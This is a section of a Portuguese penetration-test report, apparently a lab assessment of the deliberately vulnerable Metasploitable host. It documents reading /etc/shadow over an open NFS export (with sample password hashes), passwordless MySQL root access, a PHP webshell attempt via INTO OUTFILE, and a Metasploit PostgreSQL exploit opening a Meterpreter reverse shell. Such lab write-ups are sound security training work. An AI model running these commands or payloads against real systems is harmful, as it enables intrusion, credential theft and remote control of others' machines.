[← Voltar ao Relatório Principal](../README.md)

---

# 05 — Dados Expostos

> *"Quando os dados saem sem resistência — NFS, MySQL, PostgreSQL e mais."*

<p>
  <img src="https://img.shields.io/badge/SEVERIDADE-ALTA-orange?style=for-the-badge" alt="Alto"/>
  <img src="https://img.shields.io/badge/DATABASES-5_expostos-red?style=for-the-badge" alt="5 DBs"/>
  <img src="https://img.shields.io/badge/DADOS-passwd_+_shadow-black?style=for-the-badge" alt="Dados"/>
</p>

---

## Resumo de Exposição

| Vetor | Dados Acessados | Autenticação | Impacto |
|:------|:----------------|:-------------|:--------|
| NFS (`/` exportado) | Filesystem inteiro | Nenhuma | `/etc/shadow`, `/etc/passwd` |
| MySQL root | 6 databases | Sem senha | `dvwa`, `metasploit`, `owasp10`, `tikiwiki` |
| PostgreSQL | 3 databases | `postgres:postgres` | Meterpreter via payload |
| Ghostcat (AJP) | `WEB-INF/web.xml` | Nenhuma | Configuração do Tomcat |

---

## NFS — Filesystem Root Exportado

> **O diretório raiz `/` inteiro está exportado para qualquer host (`*`).**

### Verificação

```bash
/usr/sbin/showmount -e 192.168.100.227
```

```
Export list for 192.168.100.227:
/ *
```

### Montagem e Exfiltração

```bash
# Montar o filesystem
sudo mount -t nfs 192.168.100.227:/ mounts/root

# Ler /etc/shadow diretamente
sudo head -n 5 mounts/root/etc/shadow
```

### `/etc/shadow` Exfiltrado

```
root:$1$/avpfBJ1$x0z8w5UF9Iv./DR9E9Lid.:14747:0:99999:7:::
daemon:*:14684:0:99999:7:::
bin:*:14684:0:99999:7:::
sys:$1$fUX6BPOt$Miyc3UpOzQJqz4s5wFD9l0:14742:0:99999:7:::
sync:*:14684:0:99999:7:::
```

### Prova Visual

![NFS Shadow](../assets/nfs-shadow.png)

> Evidência: [`logs/nfs_exports.txt`](../logs/nfs_exports.txt) · [`logs/nfs_shadow.txt`](../logs/nfs_shadow.txt)

### Arquivos Exfiltrados (Loot)

| Arquivo | Descrição |
|:--------|:----------|
| [`loot/metasploitable-passwd`](../loot/metasploitable-passwd) | Cópia completa de `/etc/passwd` |
| [`loot/metasploitable-shadow`](../loot/metasploitable-shadow) | Cópia de `/etc/shadow` com hashes |
| [`loot/unshadowed.txt`](../loot/unshadowed.txt) | Merge para cracking com John |

> O cracking destes hashes está documentado em [03 — Credenciais](03-credenciais.md#-fase-4--cracking-do-etcshadow).

---

## MySQL — Root Sem Senha

> O servidor MySQL aceita conexões root **sem qualquer autenticação**.

### Reprodução

```bash
mysql -h 192.168.100.227 -uroot --skip-ssl -e "SHOW DATABASES;"
```

### Resultado

```
+--------------------+
| Database           |
+--------------------+
| information_schema |
| dvwa               |
| metasploit         |
| mysql              |
| owasp10            |
| tikiwiki           |
| tikiwiki195        |
+--------------------+
```

> 6 databases acessíveis incluindo `dvwa`, `metasploit` e `tikiwiki` — todas contêm dados sensíveis das respectivas aplicações.

### Tentativa de Webshell (bloqueada)

```bash
mysql -h 192.168.100.227 -uroot --skip-ssl \
  -e "SELECT '<?php system(\$_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/shell.php';"
```

```
ERROR 1 (HY000): Can't create/write to file '/var/www/shell.php' (Errcode: 13)
```

> Permissões de filesystem impediram a escrita de webshell, mas o acesso de leitura a todos os dados permanece irrestrito.

> 📄 Evidência: [`logs/mysql_root.txt`](../logs/mysql_root.txt) · [`logs/mysql_webshell.txt`](../logs/mysql_webshell.txt)

---

## PostgreSQL — Acesso + Meterpreter

### Acesso ao Banco

```bash
PGPASSWORD=postgres psql -h 192.168.100.227 -U postgres \
  -c 'SELECT datname FROM pg_database;'
```

```
  datname
-----------
 template1
 template0
 postgres
(3 rows)
```

### Escalação via Meterpreter

```bash
msfconsole -q -x "
  use exploit/linux/postgres/postgres_payload;
  set RHOSTS 192.168.100.227;
  set USERNAME postgres;
  set PASSWORD postgres;
  set PAYLOAD linux/x86/meterpreter/reverse_tcp;
  set LHOST 10.0.0.1;
  set LPORT 5593;
  run;
"
```

```
[*] Meterpreter session opened (10.0.0.1:5593 -> 192.168.100.227:...)

meterpreter > getuid
Server username: postgres
```

> 📄 Evidência: [`logs/postgres_access.txt`](../logs/postgres_access.txt) · [`logs/postgres_shell.txt`](../logs/postgres_shell.txt)

---

## Tomcat — Credenciais Expostas

O arquivo `tomcat-users.xml` foi exfiltrado via NFS mount, confirmando as credenciais padrão:

| Arquivo | Descrição |
|:--------|:----------|
| [`loot/tomcat-users.xml`](../loot/tomcat-users.xml) | Credenciais do Tomcat Manager |

---

## Mapa de Exposição de Dados

![Mapa de Exposição de Dados](../assets/diagrams/05-dados-expostos.png)


---

[⬅️ Anterior: Aplicações Web](04-aplicacoes-web.md) · [➡️ Próximo: Desktop Remoto](06-desktop-remoto.md)
